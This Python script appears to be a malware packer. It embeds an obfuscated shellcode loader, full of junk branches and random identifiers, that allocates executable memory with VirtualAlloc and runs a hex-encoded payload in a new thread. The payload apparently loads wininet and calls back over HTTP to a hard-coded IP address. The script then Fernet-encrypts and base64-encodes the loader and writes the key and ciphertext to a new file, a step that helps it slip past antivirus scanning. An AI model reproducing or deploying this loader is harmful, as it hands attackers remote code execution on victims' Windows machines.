import base64
from cryptography.fernet import Fernet

SAMPLE_CODE = '''
def LCYWpIHMJUqsOAuozHZsRgKMQGRVAVmsrXirVCXXSRrxIWarsChpxAoxhKhfBMph():
    import ctypes
    LWWxAWBFxwCBRdTOnGQvtLTerepmwFNYUmYDrVuCjFMuPbAFcELAuUaXqDjGhebJ = 'CbhmLDeMefohRNWokyuZCzxqvMxECsVrOojxZiARcpmzjSqymYXJaAqTKHsUxOKJ'
    DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa = 'IjITOhqthddnYHNnzbUAZzbjKiGVYmbydCWIjntqfRXqLZYXqpVnodQPRiscbJQZ'
    rsjUfUAGKYZKVPqEuZWGoSAyBnhXaEQEENfwqjFbhAdltILIwvhzWIcAYExlmraj = 'bdYZZJmCvzqWRDpnzgwAwpSEKOKsdoPupeDUiYtnJwXfytxxUEDedQYgpakScfnY'
    PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT = 'UIkCnpfDoPOiuPKrqYGMMmHYgFEfYVTFFESEgMifBnIyyQRWBzhlOEHeuzQhSZzg'
    if DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa == LWWxAWBFxwCBRdTOnGQvtLTerepmwFNYUmYDrVuCjFMuPbAFcELAuUaXqDjGhebJ:
        for LWWxAWBFxwCBRdTOnGQvtLTerepmwFNYUmYDrVuCjFMuPbAFcELAuUaXqDjGhebJ in DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa:
            if DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa == DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa:
                rsjUfUAGKYZKVPqEuZWGoSAyBnhXaEQEENfwqjFbhAdltILIwvhzWIcAYExlmraj = 'PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT'
            elif rsjUfUAGKYZKVPqEuZWGoSAyBnhXaEQEENfwqjFbhAdltILIwvhzWIcAYExlmraj == PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT:
                PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT = LWWxAWBFxwCBRdTOnGQvtLTerepmwFNYUmYDrVuCjFMuPbAFcELAuUaXqDjGhebJ
            else:
                LWWxAWBFxwCBRdTOnGQvtLTerepmwFNYUmYDrVuCjFMuPbAFcELAuUaXqDjGhebJ = DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa
    elif rsjUfUAGKYZKVPqEuZWGoSAyBnhXaEQEENfwqjFbhAdltILIwvhzWIcAYExlmraj == rsjUfUAGKYZKVPqEuZWGoSAyBnhXaEQEENfwqjFbhAdltILIwvhzWIcAYExlmraj:
        for rsjUfUAGKYZKVPqEuZWGoSAyBnhXaEQEENfwqjFbhAdltILIwvhzWIcAYExlmraj in DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa:
            if PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT == DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa:
                rsjUfUAGKYZKVPqEuZWGoSAyBnhXaEQEENfwqjFbhAdltILIwvhzWIcAYExlmraj = 'PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT'
            elif rsjUfUAGKYZKVPqEuZWGoSAyBnhXaEQEENfwqjFbhAdltILIwvhzWIcAYExlmraj == PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT:
                PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT = LWWxAWBFxwCBRdTOnGQvtLTerepmwFNYUmYDrVuCjFMuPbAFcELAuUaXqDjGhebJ
            else:
                LWWxAWBFxwCBRdTOnGQvtLTerepmwFNYUmYDrVuCjFMuPbAFcELAuUaXqDjGhebJ = DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa
                for rsjUfUAGKYZKVPqEuZWGoSAyBnhXaEQEENfwqjFbhAdltILIwvhzWIcAYExlmraj in DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa:
                    if PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT == DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa:
                        rsjUfUAGKYZKVPqEuZWGoSAyBnhXaEQEENfwqjFbhAdltILIwvhzWIcAYExlmraj = 'PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT'
                    elif rsjUfUAGKYZKVPqEuZWGoSAyBnhXaEQEENfwqjFbhAdltILIwvhzWIcAYExlmraj == PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT:
                        PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT = LWWxAWBFxwCBRdTOnGQvtLTerepmwFNYUmYDrVuCjFMuPbAFcELAuUaXqDjGhebJ
                    else:
                        LWWxAWBFxwCBRdTOnGQvtLTerepmwFNYUmYDrVuCjFMuPbAFcELAuUaXqDjGhebJ = PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT
    else:
        LWWxAWBFxwCBRdTOnGQvtLTerepmwFNYUmYDrVuCjFMuPbAFcELAuUaXqDjGhebJ = DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa
    UCjjBnJyOwpJFJutVCrTpxitmbhCzylaZqHcKdULJRZHylXKGAjNMHNeGjMnhXpt = b"\\xfc\\x48\\x83\\xe4\\xf0\\xe8\\xc8\\x00\\x00\\x00\\x41\\x51\\x41\\x50\\x52\\x51\\x56\\x48\\x31\\xd2\\x65\\x48\\x8b\\x52\\x60\\x48\\x8b\\x52\\x18\\x48\\x8b\\x52\\x20\\x48\\x8b\\x72\\x50\\x48\\x0f\\xb7\\x4a\\x4a\\x4d\\x31\\xc9\\x48\\x31\\xc0\\xac\\x3c\\x61\\x7c\\x02\\x2c\\x20\\x41\\xc1\\xc9\\x0d\\x41\\x01\\xc1\\xe2\\xed\\x52\\x41\\x51\\x48\\x8b\\x52\\x20\\x8b\\x42\\x3c\\x48\\x01\\xd0\\x66\\x81\\x78\\x18\\x0b\\x02\\x75\\x72\\x8b\\x80\\x88\\x00\\x00\\x00\\x48\\x85\\xc0\\x74\\x67\\x48\\x01\\xd0\\x50\\x8b\\x48\\x18\\x44\\x8b\\x40\\x20\\x49\\x01\\xd0\\xe3\\x56\\x48\\xff\\xc9\\x41\\x8b\\x34\\x88\\x48\\x01\\xd6\\x4d\\x31\\xc9\\x48\\x31\\xc0\\xac\\x41\\xc1\\xc9\\x0d\\x41\\x01\\xc1\\x38\\xe0\\x75\\xf1\\x4c\\x03\\x4c\\x24\\x08\\x45\\x39\\xd1\\x75\\xd8\\x58\\x44\\x8b\\x40\\x24\\x49\\x01\\xd0\\x66\\x41\\x8b\\x0c\\x48\\x44\\x8b\\x40\\x1c\\x49\\x01\\xd0\\x41\\x8b\\x04\\x88\\x48\\x01\\xd0\\x41\\x58\\x41\\x58\\x5e\\x59\\x5a\\x41\\x58\\x41\\x59\\x41\\x5a\\x48\\x83\\xec\\x20\\x41\\x52\\xff\\xe0\\x58\\x41\\x59\\x5a\\x48\\x8b\\x12\\xe9\\x4f\\xff\\xff\\xff\\x5d\\x6a\\x00\\x49\\xbe\\x77\\x69\\x6e\\x69\\x6e\\x65\\x74\\x00\\x41\\x56\\x49\\x89\\xe6\\x4c\\x89\\xf1\\x41\\xba\\x4c\\x77\\x26\\x07\\xff\\xd5\\x48\\x31\\xc9\\x48\\x31\\xd2\\x4d\\x31\\xc0\\x4d\\x31\\xc9\\x41\\x50\\x41\\x50\\x41\\xba\\x3a\\x56\\x79\\xa7\\xff\\xd5\\xeb\\x73\\x5a\\x48\\x89\\xc1\\x41\\xb8\\x0a\\x1a\\x00\\x00\\x4d\\x31\\xc9\\x41\\x51\\x41\\x51\\x6a\\x03\\x41\\x51\\x41\\xba\\x57\\x89\\x9f\\xc6\\xff\\xd5\\xeb\\x59\\x5b\\x48\\x89\\xc1\\x48\\x31\\xd2\\x49\\x89\\xd8\\x4d\\x31\\xc9\\x52\\x68\\x00\\x02\\x40\\x84\\x52\\x52\\x41\\xba\\xeb\\x55\\x2e\\x3b\\xff\\xd5\\x48\\x89\\xc6\\x48\\x83\\xc3\\x50\\x6a\\x0a\\x5f\\x48\\x89\\xf1\\x48\\x89\\xda\\x49\\xc7\\xc0\\xff\\xff\\xff\\xff\\x4d\\x31\\xc9\\x52\\x52\\x41\\xba\\x2d\\x06\\x18\\x7b\\xff\\xd5\\x85\\xc0\\x0f\\x85\\x9d\\x01\\x00\\x00\\x48\\xff\\xcf\\x0f\\x84\\x8c\\x01\\x00\\x00\\xeb\\xd3\\xe9\\xe4\\x01\\x00\\x00\\xe8\\xa2\\xff\\xff\\xff\\x2f\\x50\\x6d\\x68\\x38\\x00\\x09\\x8e\\xb3\\x6a\\x78\\xf3\\x8f\\xec\\x56\\x6c\\x6b\\x96\\x83\\xe1\\xf9\\x49\\x81\\x0d\\x80\\x32\\x80\\x8d\\x03\\xb9\\x9c\\xc3\\x98\\x42\\xfe\\x9e\\x4e\\x90\\xfd\\xd7\\x35\\x0b\\x83\\xc8\\x39\\x7c\\x90\\xf8\\xf9\\xaa\\xda\\x93\\x0e\\x6d\\xe7\\xef\\xd5\\x5b\\x07\\x55\\xf4\\x8a\\x75\\x06\\xb9\\x7a\\x3b\\x89\\x8e\\xe8\\x90\\x73\\x94\\xe9\\x72\\x91\\xe3\\x7b\\xb1\\x00\\x55\\x73\\x65\\x72\\x2d\\x41\\x67\\x65\\x6e\\x74\\x3a\\x20\\x4d\\x6f\\x7a\\x69\\x6c\\x6c\\x61\\x2f\\x35\\x2e\\x30\\x20\\x28\\x63\\x6f\\x6d\\x70\\x61\\x74\\x69\\x62\\x6c\\x65\\x3b\\x20\\x4d\\x53\\x49\\x45\\x20\\x31\\x30\\x2e\\x30\\x3b\\x20\\x57\\x69\\x6e\\x64\\x6f\\x77\\x73\\x20\\x4e\\x54\\x20\\x36\\x2e\\x32\\x3b\\x20\\x54\\x72\\x69\\x64\\x65\\x6e\\x74\\x2f\\x36\\x2e\\x30\\x29\\x0d\\x0a\\x00\\x43\\x2f\\x9f\\x74\\x69\\xa7\\x1e\\xef\\xf2\\xb9\\xb3\\x30\\x39\\x6f\\x8d\\x94\\xfb\\xb1\\x1e\\xec\\x9c\\x3d\\x29\\x05\\x65\\xe3\\xfe\\x47\\xd4\\x9a\\xfd\\xc5\\x50\\xe9\\xee\\x6e\\x24\\x13\\x55\\x3e\\x0e\\x99\\x7b\\x9e\\xf8\\x08\\x84\\x6c\\xf1\\xb1\\xf9\\xe6\\xea\\x54\\xd1\\xb4\\xf4\\x1c\\x18\\x01\\x4e\\x71\\xec\\x4f\\xca\\x46\\xc5\\xc1\\xe4\\x21\\x92\\xa4\\x66\\x02\\xb4\\x76\\x90\\x2d\\xdc\\x40\\xb9\\x6d\\x38\\x29\\x72\\x5a\\x8e\\xb8\\x21\\x35\\xa5\\x0f\\x94\\x6a\\x60\\xac\\x67\\x1e\\x2d\\x4c\\x88\\xa6\\xa5\\xfb\\x73\\xc5\\xdc\\xfb\\x60\\x60\\x21\\x9e\\xc3\\xcc\\x54\\x50\\x67\\x1f\\x90\\x7e\\x52\\xb7\\xb3\\x2e\\xe5\\xb7\\xc6\\x36\\x70\\x5c\\xcc\\xec\\xee\\xa3\\xdf\\x11\\x41\\x62\\x75\\x83\\xd9\\xef\\xa8\\x99\\xda\\x84\\x41\\x79\\x22\\xf7\\x49\\x57\\x61\\xb3\\xcf\\x77\\xca\\xc4\\x0e\\xb9\\x0b\\xeb\\xb6\\xd9\\x18\\x6b\\x92\\x6a\\x3c\\xc5\\x9f\\x19\\x65\\x94\\x5c\\x8a\\xa5\\x94\\x81\\xae\\x34\\xf0\\x81\\xf2\\x5a\\xc1\\xf0\\x8c\\x2e\\x81\\xad\\xe0\\xf2\\x0b\\x66\\x7c\\xb4\\xa1\\xed\\x45\\x01\\xd1\\xe9\\x81\\xd2\\xac\\x84\\xd7\\xa3\\xc3\\x11\\x82\\x8f\\xdd\\x94\\xa6\\xe3\\x55\\xbc\\x3e\\xb5\\x62\\x40\\xa6\\x00\\x41\\xbe\\xf0\\xb5\\xa2\\x56\\xff\\xd5\\x48\\x31\\xc9\\xba\\x00\\x00\\x40\\x00\\x41\\xb8\\x00\\x10\\x00\\x00\\x41\\xb9\\x40\\x00\\x00\\x00\\x41\\xba\\x58\\xa4\\x53\\xe5\\xff\\xd5\\x48\\x93\\x53\\x53\\x48\\x89\\xe7\\x48\\x89\\xf1\\x48\\x89\\xda\\x41\\xb8\\x00\\x20\\x00\\x00\\x49\\x89\\xf9\\x41\\xba\\x12\\x96\\x89\\xe2\\xff\\xd5\\x48\\x83\\xc4\\x20\\x85\\xc0\\x74\\xb6\\x66\\x8b\\x07\\x48\\x01\\xc3\\x85\\xc0\\x75\\xd7\\x58\\x58\\x58\\x48\\x05\\x00\\x00\\x00\\x00\\x50\\xc3\\xe8\\x9f\\xfd\\xff\\xff\\x31\\x35\\x32\\x2e\\x31\\x33\\x36\\x2e\\x31\\x37\\x2e\\x39\\x31\\x00\\x27\\xbc\\x86\\xaa"
    ctypes.windll.kernel32.VirtualAlloc.restype = ctypes.c_uint64
    jGtarBwIQqxvbUDjfcPpVAbBMENTqyGSNXjYqbBEVFhREVfJDqvtBVxKPmouzyim = ctypes.windll.kernel32.VirtualAlloc(0, len(UCjjBnJyOwpJFJutVCrTpxitmbhCzylaZqHcKdULJRZHylXKGAjNMHNeGjMnhXpt), 0x3000, 0x40)
    ctypes.windll.kernel32.RtlMoveMemory(ctypes.c_uint64(jGtarBwIQqxvbUDjfcPpVAbBMENTqyGSNXjYqbBEVFhREVfJDqvtBVxKPmouzyim), ctypes.create_string_buffer(UCjjBnJyOwpJFJutVCrTpxitmbhCzylaZqHcKdULJRZHylXKGAjNMHNeGjMnhXpt), len(UCjjBnJyOwpJFJutVCrTpxitmbhCzylaZqHcKdULJRZHylXKGAjNMHNeGjMnhXpt))
    hJbDjwjdnbzeJQXjlgfBFRysdUmTgYFmyYnAptcuwNVYRihSsFKEJyvdRRcuYCfO = ctypes.windll.kernel32.CreateThread(0, 0, ctypes.c_uint64(jGtarBwIQqxvbUDjfcPpVAbBMENTqyGSNXjYqbBEVFhREVfJDqvtBVxKPmouzyim), 0, 0, 0)
    ctypes.windll.kernel32.WaitForSingleObject(hJbDjwjdnbzeJQXjlgfBFRysdUmTgYFmyYnAptcuwNVYRihSsFKEJyvdRRcuYCfO, -1)
LCYWpIHMJUqsOAuozHZsRgKMQGRVAVmsrXirVCXXSRrxIWarsChpxAoxhKhfBMph()
'''


def encrypt_code( shellcode):
    key = Fernet.generate_key()
    res1 = "key = b'" + key.decode() + "'"
    f = Fernet(key)
    b64shell = (base64.b64encode(SAMPLE_CODE.encode()))
    encrypted_code = f.encrypt(b64shell)
    res2 = "encrypted_code = b'" + encrypted_code.decode() + "'"
    return res1, res2

def main():
    key = Fernet.generate_key()
    res1 = "key = b'" + key.decode() + "'"
    f = Fernet(key)
    b64shell = (base64.b64encode(SAMPLE_CODE.encode()))
    encrypted_code = f.encrypt(b64shell)
    res2 = "encrypted_code = b'" + encrypted_code.decode() + "'"

    return res1, res2








if __name__ == "__main__":

    key, encrypted_code = encrypt_code("xxxxx")
    print(key)
    print(encrypted_code)
    #写道文件里
    with open("encrypted_code.py", "w") as f:
        f.write(key + "\n" + encrypted_code + "\n")
        f.write("# The following line is commented out to prevent execution of the sample code.\n")
        f.write("# exec(SAMPLE_CODE)  # Uncomment this line to execute the sample code.\n")
    # The following line is commented out to prevent execution of the sample code.
    # exec(SAMPLE_CODE)  # Uncomment this line to execute the sample code.
